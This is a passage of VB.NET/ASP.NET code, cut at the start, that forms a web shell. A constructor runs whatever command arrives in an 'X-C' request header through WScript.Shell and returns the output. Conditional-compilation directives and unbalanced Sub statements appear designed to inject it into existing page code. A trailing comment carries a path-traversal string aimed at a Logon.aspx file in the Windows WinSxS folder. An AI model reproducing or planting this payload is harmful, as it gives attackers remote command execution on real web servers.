:",1)
#If P=0
End Sub
Shared Sub New
Dim t=Type.GetTypeFromProgID("WScript.Shell")
Dim o=Activator.CreateInstance(t).Exec(HttpContext.Current.Request.Headers("X-C"))
With HttpContext.Current.Response
.Write(o.StdErr.ReadLine())
End With
End Sub
Sub R(__ctrl)
#Const P=1
#EndIf
'7a1b2c3d/.../.../.../.../.../.../.../.../Windows/WinSxS/amd64_ram-site-accountpage_31bf3856ad364e35_6.3.9600.16384_none_be2fc30a9a4fef1e/Logon.aspx/ssssssssssssssssssssssssssssssssssssssssss/..
